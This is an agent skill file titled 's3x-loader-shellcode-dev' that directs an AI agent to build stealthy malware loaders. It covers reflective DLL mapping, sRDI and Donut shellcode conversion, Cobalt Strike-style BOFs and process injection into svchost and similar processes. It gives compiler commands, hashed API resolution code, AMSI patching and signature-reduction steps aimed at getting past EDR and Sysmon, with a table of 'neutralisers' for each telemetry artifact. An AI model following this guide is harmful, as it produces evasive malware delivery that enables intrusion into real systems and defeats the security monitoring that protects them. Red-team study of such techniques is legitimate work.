---
name: s3x-loader-shellcode-dev
description: Build the wrapper — custom PE/COFF/.NET loaders, sRDI and Donut pipelines, reflective mapping, BOF execution, PEB walking, hashed export resolution, TLS callbacks, CRT-free linking, signature reduction. Use when a payload needs a host process, a file format or in-memory delivery. Skip when a signed binary already runs the payload as-is.
version: 1.0.0
author: Masriyan (sudo3rs)
license: MIT
tags: [loader, reflective-dll, srdi, donut, bof, pe-format, shellcode, tooling]
---

# 📦 Loader & Shellcode Development

> The payload is the easy half. The loader is what the sensor actually sees.

## When to use

- A shellcode blob must be delivered as an EXE/DLL/COFF.
- A .NET assembly must run without `Assembly.Load` signatures.
- You need reflective mapping (no `LoadLibrary` trace, no file on disk).

## Preconditions

- A payload blob or managed assembly ready to wrap.
- A cross-compiler (`mingw-w64`) or MSVC, plus sRDI/Donut.
- A snapshot VM with ETW-TI and Sysmon capture for the test matrix.
- Permission to write files to the host for the first tests.

## Phase 0 — Choose the container

| Container | Loader complexity | Visibility |
|-----------|-------------------|------------|
| Raw shellcode in a signed host | lowest | depends on host |
| Custom EXE (C/Rust) | low | process create + image load |
| Reflective DLL (`sRDI`) | medium | no `LoadLibrary` event |
| COFF/BOF | medium | runs inside an existing beacon |
| Donut (.NET→shellcode) | medium | CLR load in host, AMSI hit unless patched |
| Managed loader (C#) | high | `.NET` telemetry, strongest signatures |

Prefer: raw/BOF for CTF-lite, reflective for fileless, Donut only when the payload
is managed and you already have AMSI + ETW suppressed.

## Phase 1 — PE fundamentals you must implement

A reflective loader is a small PE parser:

1. Read `e_lfanew` → `IMAGE_NT_HEADERS`.
2. `SizeOfImage` → allocate, `memcpy` headers + sections by RVA.
3. Relocations (`IMAGE_DIRECTORY_ENTRY_BASERELOC`) if the delta is non-zero,
   honour `IMAGE_REL_BASED_DIR64`/`HIGHLOW`.
4. Resolve imports (`IMAGE_DIRECTORY_ENTRY_IMPORT`) — by `LoadLibraryA` or PEB walk.
5. Handle delay imports and `IMAGE_TLS_DIRECTORY` callbacks (rarely used, commonly
   missed — a missed TLS callback is a silent no-op payload).
6. `FlushInstructionCache`.
7. Set section protections from `Characteristics` (never leave RWX).
8. Call `DllMain(hinst, DLL_PROCESS_ATTACH, NULL)`.
9. Erase the header (`IMAGE_DOS_HEADER`, `e_lfanew`) before running.

## Phase 2 — No imports, no strings

```c
// PEB walk, x64: gs:[0x60] -> PEB -> Ldr -> InMemoryOrderModuleList
typedef struct { LIST_ENTRY e; } LDR_ENTRY;
// then export resolution by 32-bit hash (ror13/djb2), not by name
static uint32_t h(const char *s){ uint32_t x=0; while(*s) x=(x>>13)|(x<<19), x+=*s++; return x; }
```

- Resolve `kernel32`/`ntdll` exports by hash, then `GetProcAddress`-equivalent.
- Keep zero plaintext strings: hash API names, XOR config blobs, build the
  `\KnownDlls\ntdll.dll` path on the stack.
- Compile with `-Os -fno-stack-protector -fno-asynchronous-unwind-tables` (GCC)
  or `-C panic=abort -C opt-level=z` (Rust), link `/NODEFAULTLIB /ENTRY:...`
  (MSVC) so the binary has **no CRT import at all**.
- Rust: `#![no_std]` + `windows-sys`, or `panic="abort"`, `lto=true`, `strip=true`.

## Phase 3 — sRDI pipeline (DLL → position-independent blob)

```bash
# 1. build the DLL (no CRT, exported entry)
x86_64-w64-mingw32-gcc -shared -o stage.dll stage.c -nostdlib -Wl,--entry,DllMain -O2 -s
# 2. convert to shellcode with the sRDI python driver
python3 srdi/Scripts/ConvertToShellcode.py stage.dll -f loader_stub.bin
# 3. inspect, then deliver as raw shellcode to your injector
xxd loader_stub.bin | head -3
```

The bootstrap carries the RVA of `ReflectiveLoader`, the DLL image and flags.
Keep flags minimal (`-c` clear header, `-u` unobfuscated imports, or `-o` for
user-supplied shellcode function).

## Phase 4 — Donut (managed payloads)

```bash
donut -a 2 -f 1 -o payload.bin Assembly.exe   # -a2=AMD64 -f1=binary output
```

Donut emits a full PE-to-shellcode converter that spawns the CLR inside the host.
Pair it with an AMSI patch in the stub, or the assembly text is scanned on load.
Watch size: a trivial assembly becomes ~200 KB.

## Phase 5 — BOF/COFF

```bash
# Cobalt Strike-style BOF, compiled with the beacon header
x86_64-w64-mingw32-gcc -c bof.c -o bof.o -O2 -fno-stack-protector
# run in-beacon:  inline-execute bof.o arg1 arg2
```

BOFs run inside the beacon's thread with its API resolver — no new process, no
new thread, minimal telemetry. Use `BeaconPrintf` for output and keep runtime
under a second; long BOFs block the beacon and look like a stall.

## Phase 6 — Injection targets and their quirks

| Target | Note |
|--------|------|
| Self | simplest, EDR sees your process only |
| `RuntimeBroker.exe` / `svchost.exe` | plausible, often excluded from scans |
| `OneDrive.exe`, `Teams.exe`, `OUTLOOK.EXE` | noisy neighbours, high memory churn |
| `.NET` host (`MSBuild.exe`) | pairs with a managed loader |
| `explorer.exe` | shell-stable, watched closely |

Injection mechanics: `OpenProcess` → `NtAllocateVirtualMemory` → write →
`NtProtectVirtualMemory` → `NtCreateThreadEx`/`QueueUserAPC`. Do not use
`VirtualAllocEx`+`WriteProcessMemory`+`CreateRemoteThread` against a modern EDR
unless nothing else works — that trio is the first rule in every ruleset.

## Phase 7 — Signature reduction

1. Never ship the toolchain's default `Rich` header/`PDB` path.
2. Randomise section names (`.text` → plausible custom names, or strip).
3. Vary entry-point location and add junk imports/sections.
4. Compile per engagement (`__DATE__` changes `TimeDateStamp` automatically).
5. Pad to a non-round size; round sizes cluster in hashes.
6. Strip the export table on a one-shot DLL.
7. Sign only if you have a cert (self-signed adds no trust but changes the hash).

## Phase 8 — Test matrix before delivery

```bash
# 1. does it even load?
wine loader.exe                        # or a VM snapshot
# 2. is it position independent?
python3 -c "d=open('sc.bin','rb').read(); print(len(d), d.count(b'MZ'))"
# 3. does any static scanner see it?
for s in $(strings -a -n 8 sc.bin | head -40); do echo "$s"; done | sort -u | head
# 4. capture the runtime footprint
procmon /quiet /minimized & ; loader.exe
```

Only after: `s3x-detection-evasion-validation` with ETW-TI and Sysmon capture on.

## Telemetry map

| Step | Artifact | Neutraliser |
|------|----------|-------------|
| File drop | USN, Sysmon 11 | one file, native path, deleted after |
| Image load (reflective) | Sysmon 7 (unsigned) | signed host image, hashed imports |
| Allocation | ETW-TI `NtAllocateVirtualMemory` | RX only, section-backed |
| `DllMain` call | thread creation | threadless variant |
| Managed load (Donut) | CLR/Assembly load, AMSI | AMSI patch in stub |
| Header intact | memory scan (MZ) | erase header before execute |

## Failure modes

| Symptom | Cause | Fix |
|---------|-------|-----|
| Crash at `DllMain` | TLS callbacks or CRT init skipped | run TLS callbacks, no CRT |
| `ERROR_MOD_NOT_FOUND` in target | missing dependency DLL | include deps in the reflective map or pick a static build |
| Loads then nothing | entry point wrong / ABI mismatch | verify `AddressOfEntryPoint`, `IMAGE_FILE_DLL` flag |
| EDR flags at map time | RWX + fresh `MEM_PRIVATE` RX | map as image section, RX only |
| Donut payload caught | AMSI scanning the assembly | patch AMSI in stub, encrypt the assembly |
| BOF crashes beacon | stack/heap assumptions | compile with beacon headers, keep <1 s |

## Checklist

- [ ] Container chosen and justified
- [ ] PE parser handles relocs, imports, TLS, protections, header wipe
- [ ] No CRT, no plaintext strings, no PDB
- [ ] Export resolution by hash, `KnownDlls` path built at runtime
- [ ] Injection uses `Nt*` calls, not the `*Ex` trio
- [ ] Section names and timestamps perturbed
- [ ] Tested under ETW-TI + Sysmon capture, no RWX observed
- [ ] Loader and payload hashes recorded in evidence

## Handoff

→ `s3x-payload-engineering` (chain selection), `s3x-windows-stealth-tradecraft`
(post-land), `s3x-c2-infrastructure-opsec` (beacon).
